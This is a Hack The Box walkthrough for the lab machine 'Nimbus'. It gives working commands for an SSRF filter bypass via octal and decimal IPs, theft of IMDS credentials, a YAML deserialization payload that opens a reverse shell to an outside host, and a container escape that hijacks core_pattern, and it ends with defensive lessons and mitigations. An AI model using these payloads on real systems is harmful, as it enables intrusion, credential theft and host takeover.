---
title: "HTB Walkthrough: Nimbus"
date: 2026-06-20
draft: false
description: "Full walkthrough of the Nimbus machine on Hack The Box. Difficulty Hard, Linux. SSRF with text-based filter bypass (octal/decimal IP) → IAM temporary credential theft via IMDS → access to internal SQS queue (LocalStack) → unsafe YAML deserialization in the worker (RCE as worker) → AWS root-account credentials leaked in container environment → privileged CodeBuild container escape via core_pattern hijack."
tags: ["HackTheBox", "Linux", "Hard", "SSRF", "IMDS", "IAM", "AWS", "SQS", "YAML", "Deserialization", "RCE", "Docker", "ContainerEscape", "CorePattern", "LocalStack", "CodeBuild", "writeups"]
categories: ["HTB Walkthroughs"]
series: ["HackTheBox CPTS"]
---

{{< lead >}}
Walkthrough of **Nimbus** on Hack The Box. **Hard** difficulty, **Linux**. Port 80 serves an internal job scheduler that exposes a job preview form with two vectors: a `url` parameter with a **text-based SSRF filter** (bypassable with octal or decimal IP notation) and a `yaml_body` parameter whose backend consumer uses **`yaml.load()` without a safe Loader** (unsafe deserialization). The SSRF bypass reaches the **AWS IMDS** and steals temporary credentials for the `nimbus-web-role` IAM role, granting access to an internal **SQS** queue emulated by **LocalStack**. Sending a malicious YAML job to that queue gives **RCE as `worker`**. The worker container's environment leaks long-lived **IAM root-account credentials** (`AKIA...`) that allow creating a **CodeBuild** project with `privilegedMode: True`. The malicious buildspec locates the container's overlayfs `upperdir`, writes a core dump handler there, and **hijacks `/proc/sys/kernel/core_pattern`** (a global kernel parameter, not isolated by namespaces) — a signal collision triggers a core dump that the host kernel runs as root, copying `root.txt` to the shared `upperdir`.
{{< /lead >}}

{{< badge >}}HackTheBox{{< /badge >}}
{{< badge >}}Linux{{< /badge >}}
{{< badge >}}Hard{{< /badge >}}

---

## 🗺️ Machine Info

| Field          | Detail |
|----------------|--------|
| **Name**       | Nimbus |
| **OS**         | Linux |
| **Difficulty** | Hard |
| **IP**         | 10.129.19.163 |
| **vhost**      | nimbus.htb |
| **Techniques** | SSRF filter bypass (octal/decimal) · IMDS IAM credential theft · SQS / LocalStack · YAML unsafe deserialization (RCE) · IAM root credentials in env · CodeBuild privilegedMode · core_pattern hijack (container escape) |

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn 10.129.19.163
```

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

### 1.2 Service Detection

```bash
nmap -sC -sV -p80 nimbus.htb
```

```
PORT   STATE SERVICE VERSION
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Nimbus — Internal Job Scheduler
|_http-server-header: nginx/1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

> **💡 Attack surface:** two exposed services — SSH and HTTP. The only visible entry point is a web application, **Nimbus**, described as an *"Internal Job Scheduler"*, served on vhost `nimbus.htb`.

---

## 2. Web Enumeration

The main page is an internal job scheduling panel. Two details stand out: **Marcus** has permissions to approve SSH access, and jobs are defined in **YAML** format.

### 2.1 Subdomain Fuzzing

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -u http://nimbus.htb/ -H "Host: FUZZ.nimbus.htb" -fs 178
```

```
aws   [Status: 403, Size: 305, Words: 28, Lines: 8, Duration: 51ms]
```

> **🔍 Finding:** a vhost `aws.nimbus.htb` exists, responding with 403 — an internal endpoint not intended for direct external access.

### 2.2 Application Healthcheck

```
GET /api/v1/health
```

```json
{
  "queue":     "http://aws.nimbus.htb",
  "scheduler": "http://aws.nimbus.htb",
  "storage":   "http://aws.nimbus.htb"
}
```

> **🧠 Analysis:** all three internal microservices (`queue`, `scheduler`, `storage`) point to the same host. This is the typical **LocalStack** pattern: a single endpoint that emulates multiple AWS services (SQS, S3, CodeBuild…) in one process. Nimbus's entire backend depends on that internal endpoint.

### 2.3 The `/jobs` Section — Two Vectors

**"By URL"** → `POST /jobs/preview` with `url` parameter

The page warns: *"Internal addresses and metadata endpoints are blocked."* — an SSRF filter exists. The explicit mention is a classic HTB hint: the filter is there but likely shallow.

**"Paste YAML"** → `POST /jobs/preview` with `yaml_body` parameter

The page warns: *"Parsed with safe_load. No code execution at submission time."*

This message has a double meaning: `yaml.safe_load()` blocks dangerous tags like `!!python/object/apply:...` in the **preview** — but the phrase *"no code execution **at submission time**"* implies code **will** execute later, when the job goes through real execution, processed by a separate component (the *worker*) that doesn't necessarily use the same safe parser.

---

## 3. SSRF Exploitation — Filter Bypass

The filter blocks obvious literal representations (`169.254.169.254`, `aws.nimbus.htb`, `localhost`…). Alternative representations of the AWS metadata IP are tested:

```bash
cat > ssrf_test.sh << 'EOF'
#!/bin/bash
PAYLOADS=(
  "http://0251.0376.0251.0376/?x.yaml"
  "http://2852039166/?x.yaml"
  "http://0xA9.0xFE.0xA9.0xFE/?x.yaml"
  "http://[::ffff:169.254.169.254]/?x.yaml"
)
for p in "${PAYLOADS[@]}"; do
  echo "=== Testing: $p ==="
  curl -s -X POST http://nimbus.htb/jobs/preview \
    --data-urlencode "url=$p" | grep -i -E "block|denied|Fetched|HTTP 200"
  echo ""
done
EOF
chmod +x ssrf_test.sh && ./ssrf_test.sh
```

```
=== Testing: http://0251.0376.0251.0376/?x.yaml ===
<div class="meta">Fetched: <code>http://0251.0376.0251.0376/?x.yaml</code> · HTTP 200</div>

=== Testing: http://2852039166/?x.yaml ===
<div class="meta">Fetched: <code>http://2852039166/?x.yaml</code> · HTTP 200</div>
```

> **✅ Bypass confirmed.** **Octal notation** (`0251.0376.0251.0376`) and **decimal notation** (`2852039166`) of `169.254.169.254` are not recognised by the string-comparison filter, but are correctly resolved to that IP by the underlying HTTP client. The classic bypass for SSRF filters that compare strings instead of resolving and validating the actual destination address.

---

## 4. SSRF → IAM Credential Theft (IMDS)

With the bypass confirmed, the **Instance Metadata Service (IMDS)** is enumerated:

```bash
# Enumerate the instance's IAM role
curl -s -X POST http://nimbus.htb/jobs/preview \
  --data-urlencode "url=http://2852039166/latest/meta-data/iam/security-credentials/?x.yaml" \
  > /tmp/resp.html
grep -A 30 'class="panel"' /tmp/resp.html | sed 's/<[^>]*>//g' | grep -v '^\s*$'
```

```
nimbus-web-role
```

```bash
# Retrieve temporary credentials for the role
curl -s -X POST http://nimbus.htb/jobs/preview \
  --data-urlencode "url=http://2852039166/latest/meta-data/iam/security-credentials/nimbus-web-role?x.yaml" \
  > /tmp/resp.html
grep -A 30 'class="panel"' /tmp/resp.html | sed 's/<[^>]*>//g' | grep -v '^\s*$'
```

```json
{
  "Code":            "Success",
  "LastUpdated":     "2026-06-20T21:03:08Z",
  "Type":            "AWS-HMAC",
  "AccessKeyId":     "ASIAQX4PG7L2K9M3N5R8",
  "SecretAccessKey": "bXJ7K8mP/q2Hf+vN9wT4LcRe5Y1Aoz3DhU6gKjQs",
  "Token":           "IQoJb3JpZ2luX2VjEHQaCXVz...(long)",
  "Expiration":      "2026-06-21T03:03:08Z"
}
```

> **🔑 STS credentials obtained** for the `nimbus-web-role` role. The `ASIA...` prefix confirms they are temporary (issued by STS), not long-lived.

---

## 5. Access to Internal AWS Services (LocalStack)

```bash
export AWS_ACCESS_KEY_ID="ASIAQX4PG7L2K9M3N5R8"
export AWS_SECRET_ACCESS_KEY="bXJ7K8mP/q2Hf+vN9wT4LcRe5Y1Aoz3DhU6gKjQs"
export AWS_SESSION_TOKEN="IQoJb3JpZ2luX2VjEHQaCXVz..."
export AWS_DEFAULT_REGION="us-east-1"

aws --endpoint-url=http://aws.nimbus.htb sts get-caller-identity
```

```json
{
  "UserId":  "AROAQX4PG7L2K9M3N5R8H:i-0a1b2c3d4e5f6789a",
  "Account": "847219365028",
  "Arn":     "arn:aws:sts::847219365028:assumed-role/nimbus-web-role/i-0a1b2c3d4e5f6789a"
}
```

```bash
aws --endpoint-url=http://aws.nimbus.htb sqs list-queues
```

```json
{"QueueUrls": ["http://floci:4566/847219365028/nimbus-jobs"]}
```

> **🧠 Analysis:** the queue URL points to `floci:4566` — `floci` is the internal hostname of the **LocalStack** container, listening on its default port. The queue name, `nimbus-jobs`, is exactly the queue the scheduler uses to enqueue jobs for the worker to process.

---

## 6. RCE — Unsafe YAML Deserialization in the Worker

The app preview uses `yaml.safe_load()`. But the hint *"no code execution at submission time"* suggested the worker consuming the queue is a separate process with its own parser. A message is sent directly to `nimbus-jobs` with an unsafe YAML tag:

```bash
PAYLOAD='name: shell-test
schedule: "* * * * *"
runtime: !!python/object/apply:os.system
  - "bash -c \"bash -i >& /dev/tcp/10.10.14.211/8000 0>&1\""'

aws --endpoint-url=http://aws.nimbus.htb sqs send-message \
  --queue-url "http://floci:4566/847219365028/nimbus-jobs" \
  --message-body "$PAYLOAD"
```

```json
{
  "MD5OfMessageBody": "5a059680fd43d77e01a8e8d02219bcad",
  "MessageId":        "53d3907a-e7e1-4abc-80fb-f3561a545e11"
}
```

```bash
nc -lvnp 8000
```

```
Listening on 0.0.0.0 8000
Connection received on 10.129.19.163 55990
bash: cannot set terminal process group (1): Inappropriate ioctl for device
worker@3d9949002399:/app$
```

> **✅ RCE confirmed.** The worker deserializes the `runtime` field with `yaml.load()` without a safe Loader, executing the `os.system(...)` embedded in the `!!python/object/apply` tag. The "safe_load in the preview" never protected the system — only the frontend form.

### Stable Shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

## 7. User Flag

```bash
cat /home/worker/user.txt
```

> 🔑 User flag obtained.

---

## 8. Post-Exploitation — AWS Root Credentials Leaked in Environment

```bash
env | grep AWS
```

```
AWS_DEFAULT_REGION=us-east-1
AWS_ACCESS_KEY_ID=AKIA7P3R9X4K8M2L5VHN
AWS_SECRET_ACCESS_KEY=dM4nV/q8Hf7LcRpZ2eY1KjBxN5Aozs3T6gU9JfWh
AWS_ENDPOINT_URL=http://aws.nimbus.htb
QUEUE_URL=http://aws.nimbus.htb/847219365028/nimbus-jobs
```

> **🔍 Critical finding:** the worker container has a second AWS credential pair in its environment. Unlike the previous ones (`ASIA...`, temporary), these start with **`AKIA...`** — the prefix for **long-lived credentials**, not tied to any assumed role.

```bash
export AWS_ACCESS_KEY_ID="AKIA7P3R9X4K8M2L5VHN"
export AWS_SECRET_ACCESS_KEY="dM4nV/q8Hf7LcRpZ2eY1KjBxN5Aozs3T6gU9JfWh"
unset AWS_SESSION_TOKEN

aws --endpoint-url=http://172.18.0.2:4566 sts get-caller-identity
```

```json
{
  "UserId":  "847219365028",
  "Account": "847219365028",
  "Arn":     "arn:aws:iam::847219365028:root"
}
```

> **🏆 Maximum-impact credential:** `arn:...:root` — the **IAM root-account credentials** for the LocalStack environment. Full control over every emulated AWS service, including **CodeBuild**, which can run containers with `privilegedMode: True`.

---

## 9. Privilege Escalation — Container Escape via CodeBuild + `core_pattern`

### 9.1 Why CodeBuild

With IAM root credentials, a CodeBuild project is instantiated:

```python
import boto3

FLOCI   = 'http://floci:4566'
PROJECT = 'nimbus-poc'

cb = boto3.client(
    'codebuild',
    region_name='us-east-1',
    endpoint_url=FLOCI,
    aws_access_key_id='test',       # LocalStack does not validate credentials
    aws_secret_access_key='test',
)
```

> **🧠 Detail:** dummy credentials (`test`/`test`) are used here — LocalStack does not validate IAM authentication. This is an additional, independent flaw that the exploit leverages.

The environment is configured with `privilegedMode: True`:

```python
environment={
    'type':          'LINUX_CONTAINER',
    'computeType':   'BUILD_GENERAL1_SMALL',
    'image':         'floci/floci:latest',
    'privilegedMode': True,
}
```

`privilegedMode: True` is the equivalent of `docker run --privileged`: the build container starts with the full Linux capability set (`CapEff=0x1ffffffffff`), without the usual restrictive seccomp/AppArmor profile.

### 9.2 The `buildspec` and the Escape Technique

```yaml
version: 0.2
phases:
  build:
    commands:
      # 1. Locate this container's overlayfs upperdir on the host
      - UDIR=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /proc/self/mountinfo | head -1)
      # 2. Write the script that will run as root on the host
      - printf '#!/bin/sh\ncat /root/root.txt > %s/rootflag.txt\nchmod 777 %s/rootflag.txt\n' "$UDIR" "$UDIR" > /exploit_root.sh
      - chmod +x /exploit_root.sh
      # 3. Hijack the kernel's global core dump handler
      - echo "|${UDIR}/exploit_root.sh" > /proc/sys/kernel/core_pattern
      # 4. Force a core dump to trigger the handler
      - ulimit -c unlimited
      - bash -c 'kill -11 $$'
      - sleep 4
      # 5. Read the flag the handler wrote into the upperdir
      - cat /rootflag.txt | base64 -w0
```

**Why this works:**

1. **`/proc/sys/kernel/core_pattern`** is a **global kernel parameter**, not isolated by namespaces. When it starts with `|`, the kernel interprets the rest as a *handler program* to which it pipes the memory dump of any crashing process — and executes it as **root**, outside the container runtime, in the context of the host kernel.

2. With `privilegedMode: True` (no user namespace remapping, no restrictive seccomp), writing to that sysctl from inside the container **overwrites the real `core_pattern` of the host** that runs all the containers.

3. The **`upperdir`** from `/proc/self/mountinfo` is the **overlayfs** write layer of this container as it exists on the real host filesystem. Any file written there from inside the container is a host file — and vice versa.

4. Sending `SIGSEGV` (`kill -11 $$`), the **host** kernel invokes the handler (`exploit_root.sh`, located in the `upperdir`) **as root on the host**.

5. The script copies `/root/root.txt` to the `upperdir`, which the build can read back from inside the container.

### 9.3 Full Orchestration

The `nimbusexploit.py` script chains the entire attack automatically:

```
1. Local HTTP listener (/user, /root)
2. SSRF (octal IP) → IMDS → temporary nimbus-web-role credentials
3. Malicious YAML payload → SQS nimbus-jobs → RCE as worker → user.txt
4. Reuse of the same vulnerable worker: YAML job with Python code that
   creates the boto3 CodeBuild client and launches the privileged build
5. Build → core_pattern hijack → exploit_root.sh as host root → root.txt
6. HTTP callback → flags received in the local listener
```

---

## 10. Root Flag

```
root.txt captured via HTTP callback from the malicious buildspec.
```

> 🏁 Root flag obtained.

---

## 11. Summary and Lessons Learned

**Compromise chain:**

1. **Reconnaissance** → Nmap reveals SSH and HTTP. `aws.nimbus.htb` discovered by subdomain fuzzing. Healthcheck confirms LocalStack-style backend.
2. **SSRF bypass** → Filter compares strings, doesn't resolve IPs. `169.254.169.254` in octal (`0251.0376.0251.0376`) or decimal (`2852039166`) bypasses the filter.
3. **IMDS** → SSRF to the Instance Metadata Service → temporary STS credentials for `nimbus-web-role` (`ASIA...`).
4. **SQS** → Credentials grant access to the internal `nimbus-jobs` queue in LocalStack.
5. **YAML RCE** → Worker consumes the queue with `yaml.load()` without a safe Loader → `!!python/object/apply:os.system` → shell as `worker`.
6. **User flag** → `/home/worker/user.txt`.
7. **IAM root creds** → Environment variable `AWS_ACCESS_KEY_ID=AKIA...` in the worker container → long-lived IAM root-account credentials.
8. **CodeBuild** → With IAM root credentials, a CodeBuild project with `privilegedMode: True` is created in LocalStack.
9. **Container escape** → buildspec locates overlayfs `upperdir`, writes handler, hijacks global kernel `core_pattern`, forces core dump → host kernel runs handler as root → copies `root.txt` to `upperdir`.
10. **Root flag** → captured via HTTP callback from the buildspec.

**What I learned from this machine:**

- **SSRF filters based on string comparison are always bypassable.** The address `169.254.169.254` has dozens of equivalent representations (octal, decimal, hexadecimal, mapped IPv6, DNS rebinding…). The only robust filter resolves the address, follows all redirects, and validates the final IP against a list of prohibited ranges before allowing the request.

- **IMDSv1 is inherently vulnerable to SSRF.** The metadata endpoint responds to any GET without an additional token. With IMDSv2, the SSRF first needs to perform a PUT to obtain a token (not forwardable by most simple SSRF techniques), which raises the exploitation bar significantly.

- **A `yaml.safe_load()` in the frontend does not protect the backend if the worker uses `yaml.load()`.** The safe parser in the preview creates a false sense of security. Consistency of the deserialization mechanism at every point in the system that processes external data is mandatory — validating at input is not enough if a downstream consumer reprocesses the same data without restrictions.

- **Long-lived AWS credentials in a container's environment variables represent maximum risk.** Especially if that container has any attack surface (here, the YAML RCE). AKIA root-account credentials should simply not exist for workloads; least-privilege service roles with rotating temporary credentials are the correct mechanism.

- **`privilegedMode: True` in CodeBuild (or `--privileged` in Docker) is equivalent to root access on the host.** A privileged container can modify global kernel sysctls like `core_pattern` that are not isolated by namespaces. User namespace remapping and seccomp/AppArmor profiles that block writes to `/proc/sys/kernel/` are the correct defences.

- **The kernel `core_pattern` mechanism is a well-documented privileged container escape technique.** If an attacker can write to `/proc/sys/kernel/core_pattern` from inside a privileged container, they can execute code as root on the host by simply triggering any core dump on the system. This is not a new vulnerability — it is a known consequence of not using remapped user namespaces in combination with `privilegedMode`.

**Mitigations:**

| Vector | Mitigation |
|--------|------------|
| String-based SSRF filter | Resolve and validate the destination IP (including redirects) before allowing the request; use an allowlist instead of a denylist |
| IMDSv1 accessible without token | Enforce **IMDSv2** (mandatory PUT token, not forwardable by simple SSRF GET); block `169.254.169.254` at the network level |
| IAM role with excessive SQS permissions | Least privilege: the web app role should not be able to enqueue messages to internal processing queues |
| `yaml.load()` without safe Loader in the worker | Use `yaml.safe_load()` or `yaml.load(data, Loader=yaml.SafeLoader)` at every deserialization point, including queue consumers |
| Long-lived IAM root credentials in environment variables | Never use the root account for workloads; use least-privilege service roles with temporary credentials; never inject high-privilege secrets as env vars in containers with an attack surface |
| LocalStack without IAM credential validation | If a LocalStack-style emulator is connected to sensitive data, enable the available authentication validation and treat it as a real AWS account |
| CodeBuild with `privilegedMode: True` and no additional restrictions | Disable `privilegedMode` unless strictly necessary; use user namespace remapping; apply seccomp/AppArmor profiles that block writes to kernel sysctls |
| `/proc/sys/kernel/core_pattern` writable from a privileged container | User namespace remapping + `maskedPaths` on `/proc/sys/kernel/` in the container runtime |
